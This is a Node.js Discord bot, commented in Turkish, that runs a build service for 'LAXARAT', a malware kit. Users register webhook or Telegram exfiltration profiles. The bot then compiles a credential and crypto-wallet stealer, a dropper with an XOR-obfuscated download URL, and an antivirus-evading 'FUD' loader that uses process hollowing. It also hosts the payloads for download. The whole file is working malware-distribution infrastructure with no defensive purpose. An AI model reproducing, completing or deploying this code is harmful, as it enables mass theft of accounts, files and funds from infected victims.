require('dotenv').config();
const { Client, GatewayIntentBits, AttachmentBuilder, EmbedBuilder, SlashCommandBuilder, REST, Routes } = require('discord.js');
const { exec } = require('child_process');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const { build: fudBuild } = require('../fud/encrypt.js');

const client = new Client({ intents: [GatewayIntentBits.Guilds] });

const ORIGINAL_SRC = path.resolve(__dirname, '../src');
const ORIGINAL_DROPPER = path.resolve(__dirname, '../dropper');
const FUD_DIR = path.resolve(__dirname, '../fud');
const DOWNLOADS_DIR = 'C:\\inetpub\\quaxcheck\\downloads';
const TEMP_BASE_DIR = path.resolve(__dirname, 'temp_builds');
const DATA_FILE = path.resolve(__dirname, 'users.json');
const LOG_FILE = path.resolve(__dirname, 'builds.log');

if (!fs.existsSync(DATA_FILE)) fs.writeFileSync(DATA_FILE, JSON.stringify({ users: {} }, null, 4));
function getData() { return JSON.parse(fs.readFileSync(DATA_FILE, 'utf8')); }
function saveData(d) { fs.writeFileSync(DATA_FILE, JSON.stringify(d, null, 4)); }
function logger(msg, type = 'INFO') {
    const e = `[${new Date().toLocaleString()}] [${type}] ${msg}`;
    console.log(e); fs.appendFileSync(LOG_FILE, e + '\n');
}
[DOWNLOADS_DIR, TEMP_BASE_DIR].forEach(d => { if (!fs.existsSync(d)) fs.mkdirSync(d, { recursive: true }); });

function encryptDropperUrl(url) {
    const key = crypto.randomBytes(16), data = Buffer.from(url), enc = Buffer.alloc(data.length);
    for (let i = 0; i < data.length; i++) { let b = data[i]; b ^= (key[8+(i%8)]+i)&0xFF; b ^= (key[0+(i%8)]+i)&0xFF; enc[i] = b; }
    return { data: Array.from(enc).map(b=>'0x'+b.toString(16).padStart(2,'0')).join(', '), key: Array.from(key).map(b=>'0x'+b.toString(16).padStart(2,'0')).join(', '), length: data.length };
}

const commands = [
    new SlashCommandBuilder().setName('register').setDescription('LAXARAT sistemine kayıt olursunuz'),
    new SlashCommandBuilder().setName('add-profile').setDescription('Yeni bir exfiltration profili ekle')
        .addSubcommand(s=>s.setName('discord').setDescription('Discord Webhook profili ekle')
            .addStringOption(o=>o.setName('name').setDescription('Profil adı').setRequired(true))
            .addStringOption(o=>o.setName('webhook').setDescription('Webhook URL').setRequired(true)))
        .addSubcommand(s=>s.setName('telegram').setDescription('Telegram Bot profili ekle')
            .addStringOption(o=>o.setName('name').setDescription('Profil adı').setRequired(true))
            .addStringOption(o=>o.setName('token').setDescription('Bot Token').setRequired(true))
            .addStringOption(o=>o.setName('chatid').setDescription('Chat ID').setRequired(true))),
    new SlashCommandBuilder().setName('build').setDescription('LAXARAT Projelerini derler')
        .addSubcommand(s=>s.setName('stealer').setDescription('Stealer derlemesi yapar')
            .addStringOption(o=>o.setName('profile').setDescription('Kayıtlı profilinizi seçin').setAutocomplete(true).setRequired(true)))
        .addSubcommand(s=>s.setName('dropper').setDescription('Dropper derlemesi yapar'))
        .addSubcommand(s=>s.setName('fud').setDescription('FUD Crypter (Stealer + Şifreleme + Bellekte Çalıştırma)')
            .addStringOption(o=>o.setName('profile').setDescription('Kayıtlı profilinizi seçin').setAutocomplete(true).setRequired(true)))
].map(c=>c.toJSON());

const rest = new REST({ version: '10' }).setToken(process.env.DISCORD_TOKEN);
async function registerCommands() {
    try { logger('Slash komutları güncelleniyor...','SYSTEM'); await rest.put(Routes.applicationCommands(process.env.CLIENT_ID),{body:commands}); logger('Komutlar yüklendi.','SYSTEM'); }
    catch(e) { logger(`Komut hatası: ${e}`,'ERROR'); }
}
client.once('ready', () => { logger(`LAXARAT Build Bot Online! ${client.user.tag}`,'SYSTEM'); registerCommands(); });

// Autocomplete
client.on('interactionCreate', async interaction => {
    if (!interaction.isAutocomplete()) return;
    if (interaction.commandName !== 'build') return;
    const sub = interaction.options.getSubcommand();
    if (sub !== 'stealer' && sub !== 'fud') return;
    const d = getData(), u = d.users[interaction.user.id];
    if (!u||!u.profiles||Object.keys(u.profiles).length===0) return interaction.respond([{name:"❌ Profil yok! /add-profile ile ekleyin.",value:"none"}]);
    const f = interaction.options.getFocused(), entries = Object.entries(u.profiles);
    const filtered = entries.filter(([n])=>n.toLowerCase().includes(f.toLowerCase()));
    await interaction.respond(filtered.map(([n,p])=>({name:`${p.type==='discord'?'💬':'✈️'} ${n} (${p.type==='discord'?'Discord':'Telegram'})`,value:n})).slice(0,25));
});

// Helper: build stealer to a specific output path, returns promise
function buildStealer(profile, tempDir, outExe) {
    return new Promise((resolve, reject) => {
        fs.cpSync(ORIGINAL_SRC, tempDir, { recursive: true });
        const configPath = path.join(tempDir, 'config.h');
        let cfg = fs.readFileSync(configPath, 'utf8');
        if (profile.type === 'discord') cfg = cfg.replace(/const std::string DISCORD_WEBHOOK_URL = "[^"]*";/, `const std::string DISCORD_WEBHOOK_URL = "${profile.webhook}";`);
        else { cfg = cfg.replace(/const std::string TELEGRAM_BOT_TOKEN = "[^"]*";/, `const std::string TELEGRAM_BOT_TOKEN = "${profile.token}";`); cfg = cfg.replace(/const std::string TELEGRAM_CHAT_ID = "[^"]*";/, `const std::string TELEGRAM_CHAT_ID = "${profile.chatid}";`); }
        fs.writeFileSync(configPath, cfg);
        const cmd = `g++ -std=c++17 -O2 -DWIN32_LEAN_AND_MEAN -D_CRT_SECURE_NO_WARNINGS main.cpp sysinfo.cpp discord.cpp utils.cpp browser_data.cpp file_grabber.cpp discord_stealer.cpp mcclient.cpp telegram_stealer.cpp steam_stealer.cpp steam_dumper.cpp session_stealer.cpp crypto_scanner.cpp anti_analysis.cpp defender_utils.cpp -o ${outExe} -static -lws2_32 -liphlpapi -lnetapi32 -ladvapi32 -lshell32 -luser32 -lkernel32 -lwinhttp -lgdiplus -lgdi32 -lole32 -lshlwapi -luuid -lcrypt32 -lbcrypt`;
        exec(cmd, { cwd: tempDir }, (err, out, stderr) => { if (err) reject(stderr); else resolve(path.join(tempDir, outExe)); });
    });
}

client.on('interactionCreate', async interaction => {
    if (!interaction.isChatInputCommand()) return;
    const data = getData(), userId = interaction.user.id, userTag = interaction.user.tag;

    if (interaction.commandName === 'register') {
        if (data.users[userId]) return interaction.reply({content:'⚠️ Zaten kayıtlısınız.',ephemeral:true});
        data.users[userId] = {registered:true,profiles:{}}; saveData(data);
        logger(`Yeni kayıt: ${userTag} (${userId})`);
        return interaction.reply({content:'✅ Kayıt oldunuz! `/add-profile` ile profil ekleyin.',ephemeral:true});
    }
    if (!data.users[userId]) return interaction.reply({embeds:[new EmbedBuilder().setTitle('❌ Erişim Engellendi').setDescription('Lütfen önce `/register` kullanın.').setColor(0xff0000)],ephemeral:true});

    if (interaction.commandName === 'add-profile') {
        const sub = interaction.options.getSubcommand(), name = interaction.options.getString('name');
        if (sub==='discord') data.users[userId].profiles[name] = {type:'discord',webhook:interaction.options.getString('webhook')};
        else data.users[userId].profiles[name] = {type:'telegram',token:interaction.options.getString('token'),chatid:interaction.options.getString('chatid')};
        saveData(data); logger(`Profil eklendi: ${userTag} -> ${name} (${sub})`);
        return interaction.reply({content:`✅ **${name}** profili kaydedildi.`,ephemeral:true});
    }

    if (interaction.commandName === 'build') {
        const sub = interaction.options.getSubcommand(), buildId = crypto.randomBytes(4).toString('hex');
        await interaction.deferReply({ephemeral:true});
        await interaction.editReply({embeds:[new EmbedBuilder().setTitle('🏗️ Derleme Başlatıldı').setDescription(`**LAXARAT ${sub.toUpperCase()}** derleniyor...\n\n🆔 **Build ID:** \`${buildId}\``).setColor(0x3498db).setTimestamp()]});

        // ═══════════════════ DROPPER ═══════════════════
        if (sub === 'dropper') {
            logger(`Dropper build: ${userTag} | ${buildId}`);
            const tmp = path.join(TEMP_BASE_DIR, `drop_${buildId}`);
            try {
                fs.cpSync(ORIGINAL_DROPPER, tmp, {recursive:true});
                let qw = fs.readFileSync(path.join(tmp,'qw.cpp'),'utf8');
                const url1 = `https://quaxcheck.com.tr/api/d/${userId}.exe`, enc1 = encryptDropperUrl(url1);
                qw = qw.replace(/static const unsigned char s1\[\] = \{ 0x00 \};/,`static const unsigned char s1[] = { ${enc1.data} };`);
                qw = qw.replace(/static const unsigned char k1\[\] = \{ 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 \};/,`static const unsigned char k1[] = { ${enc1.key} };`);
                qw = qw.replace(/r \+= get_resource_data\(s2, sizeof\(s2\), k2, 2\);/,'// skip s2');
                qw = qw.replace(/r \+= get_resource_data\(s3, sizeof\(s3\), k3, 2\);/,'// skip s3');
                qw = qw.replace(/r \+= get_resource_data\(s4, sizeof\(s4\), k4, 2\);/,'// skip s4');
                qw = qw.replace(/r \+= get_resource_data\(s5, sizeof\(s5\), k5, 2\);/,'// skip s5');
                fs.writeFileSync(path.join(tmp,'qw.cpp'), qw);
                const out = `Dropper_${userId}.exe`;
                exec(`g++ -std=c++17 -O2 qw.cpp -o ${out} -static -lwininet -liphlpapi -ladvapi32 -lcrypt32 -luser32 -lkernel32 -lgdi32 -mwindows`,{cwd:tmp}, async(err,_,stderr)=>{
                    if(err){logger(`Dropper hata [${buildId}]: ${stderr}`,'ERROR');fs.rmSync(tmp,{recursive:true,force:true});return interaction.editReply({content:`❌ Hata:\n\`\`\`\n${stderr.substring(0,1000)}\n\`\`\``});}
                    const src=path.join(tmp,out),dest=path.join(DOWNLOADS_DIR,out);
                    if(fs.existsSync(src)){fs.copyFileSync(src,dest);
                        await interaction.editReply({embeds:[new EmbedBuilder().setTitle('🚀 LAXARAT Dropper Hazır').setDescription('Yükleyici derlendi.').addFields({name:'🛡️ Güvenlik',value:'`Şifreli URL`',inline:true},{name:'🆔 Build',value:`\`${buildId}\``,inline:true}).setColor(0x00ff00).setTimestamp()]});
                        await interaction.followUp({files:[new AttachmentBuilder(dest)],ephemeral:true});
                        logger(`Dropper OK: ${buildId}`);setTimeout(()=>{try{fs.rmSync(tmp,{recursive:true,force:true});}catch(e){}},5000);
                    } else {fs.rmSync(tmp,{recursive:true,force:true});await interaction.editReply({content:'❌ Dosya oluşmadı.'});}
                });
            } catch(e){if(fs.existsSync(tmp))fs.rmSync(tmp,{recursive:true,force:true});await interaction.editReply({content:`❌ ${e.message}`});}
        }

        // ═══════════════════ STEALER ═══════════════════
        if (sub === 'stealer') {
            const pName = interaction.options.getString('profile'), profile = data.users[userId].profiles[pName];
            if(!profile) return interaction.editReply({content:'❌ Geçersiz profil.'});
            logger(`Stealer build: ${userTag} | ${pName} | ${buildId}`);
            const tmp = path.join(TEMP_BASE_DIR, `steal_${buildId}`);
            try {
                const exePath = await buildStealer(profile, tmp, `${userId}.exe`);
                fs.copyFileSync(exePath, path.join(DOWNLOADS_DIR, `${userId}.exe`));
                await interaction.editReply({embeds:[new EmbedBuilder().setTitle('💎 LAXARAT Stealer Hazır').setDescription('Derlendi ve sunucuya kaydedildi.').addFields({name:'📂 Profil',value:`\`${pName}\``,inline:true},{name:'🆔 Build',value:`\`${buildId}\``,inline:true}).setColor(0x00ff00).setTimestamp()]});
                logger(`Stealer OK: ${buildId}`);setTimeout(()=>{try{fs.rmSync(tmp,{recursive:true,force:true});}catch(e){}},5000);
            } catch(e){if(fs.existsSync(tmp))fs.rmSync(tmp,{recursive:true,force:true});await interaction.editReply({content:`❌ Stealer Hata:\n\`\`\`\n${String(e).substring(0,1000)}\n\`\`\``});}
        }

        // ═══════════════════ FUD ═══════════════════
        if (sub === 'fud') {
            const pName = interaction.options.getString('profile'), profile = data.users[userId].profiles[pName];
            if(!profile) return interaction.editReply({content:'❌ Geçersiz profil.'});
            logger(`FUD build başladı: ${userTag} | ${pName} | ${buildId}`);

            const tmpStealer = path.join(TEMP_BASE_DIR, `fud_s_${buildId}`);
            const tmpFud = path.join(TEMP_BASE_DIR, `fud_c_${buildId}`);

            try {
                // ADIM 1: Stealer derle
                await interaction.editReply({embeds:[new EmbedBuilder().setTitle('🔧 FUD Build [1/4]').setDescription('Stealer derleniyor...').setColor(0xf39c12).setTimestamp()]});
                logger(`FUD [${buildId}] Adım 1: Stealer derleniyor`);
                const stealerExe = await buildStealer(profile, tmpStealer, `${userId}.exe`);

                // ADIM 2: NexarCipher ile şifrele
                await interaction.editReply({embeds:[new EmbedBuilder().setTitle('🔐 FUD Build [2/4]').setDescription('NexarCipher ile payload şifreleniyor...').setColor(0xf39c12).setTimestamp()]});
                logger(`FUD [${buildId}] Adım 2: Payload şifreleniyor`);

                const downloadUrl = `https://quaxcheck.com.tr/api/d/${userId}.exe`;
                const fudOutput = path.join(tmpFud, `FUD_${userId}.exe`);
                fs.mkdirSync(tmpFud, {recursive:true});

                // encrypt.js'nin build fonksiyonunu kullan
                await new Promise((resolve, reject) => {
                    fudBuild(stealerExe, downloadUrl, fudOutput, (err, result) => {
                        if (err) reject(err);
                        else resolve(result);
                    });
                });

                // ADIM 3: Şifreli payload'u sunucuya kaydet
                await interaction.editReply({embeds:[new EmbedBuilder().setTitle('📤 FUD Build [3/4]').setDescription('Şifreli payload sunucuya kaydediliyor...').setColor(0xf39c12).setTimestamp()]});
                logger(`FUD [${buildId}] Adım 3: Payload sunucuya kaydediliyor`);

                const encPayloadPath = stealerExe + '.enc';
                if (fs.existsSync(encPayloadPath)) {
                    fs.copyFileSync(encPayloadPath, path.join(DOWNLOADS_DIR, `${userId}.exe`));
                }

                // ADIM 4: FUD loader'ı kullanıcıya gönder
                await interaction.editReply({embeds:[new EmbedBuilder().setTitle('🛡️ FUD Build [4/4]').setDescription('FUD Loader hazırlanıyor...').setColor(0xf39c12).setTimestamp()]});
                logger(`FUD [${buildId}] Adım 4: FUD Loader gönderiliyor`);

                if (fs.existsSync(fudOutput)) {
                    const destFud = path.join(DOWNLOADS_DIR, `FUD_${userId}.exe`);
                    fs.copyFileSync(fudOutput, destFud);

                    const embed = new EmbedBuilder()
                        .setTitle('🛡️ LAXARAT FUD Crypter Hazır')
                        .setDescription('Payload şifrelendi, stub derlendi, her şey hazır!')
                        .addFields(
                            {name:'📂 Profil', value:`\`${pName}\``, inline:true},
                            {name:'🆔 Build', value:`\`${buildId}\``, inline:true},
                            {name:'🔐 Şifreleme', value:'`NexarCipher (Custom)`', inline:true},
                            {name:'🧬 Teknik', value:'`Process Hollowing`', inline:true},
                            {name:'🛡️ Anti-Analysis', value:'`Debugger + Timing + HW BP`', inline:true},
                            {name:'📦 Junk Code', value:'`Metamorfik (Benzersiz)`', inline:true}
                        )
                        .setColor(0x9b59b6).setTimestamp();

                    await interaction.editReply({embeds:[embed]});
                    await interaction.followUp({files:[new AttachmentBuilder(destFud)], ephemeral:true});
                    logger(`FUD build tamamlandı: ${buildId}`);
                } else {
                    await interaction.editReply({content:'❌ FUD Loader derlenemedi.'});
                    logger(`FUD build başarısız [${buildId}]`,'ERROR');
                }

                // Temizlik
                setTimeout(()=>{
                    try{fs.rmSync(tmpStealer,{recursive:true,force:true});}catch(e){}
                    try{fs.rmSync(tmpFud,{recursive:true,force:true});}catch(e){}
                },5000);

            } catch(e) {
                logger(`FUD hata [${buildId}]: ${e}`,'ERROR');
                if(fs.existsSync(tmpStealer))fs.rmSync(tmpStealer,{recursive:true,force:true});
                if(fs.existsSync(tmpFud))fs.rmSync(tmpFud,{recursive:true,force:true});
                await interaction.editReply({content:`❌ FUD Build Hatası:\n\`\`\`\n${String(e).substring(0,1000)}\n\`\`\``});
            }
        }
    }
});

client.login(process.env.DISCORD_TOKEN);
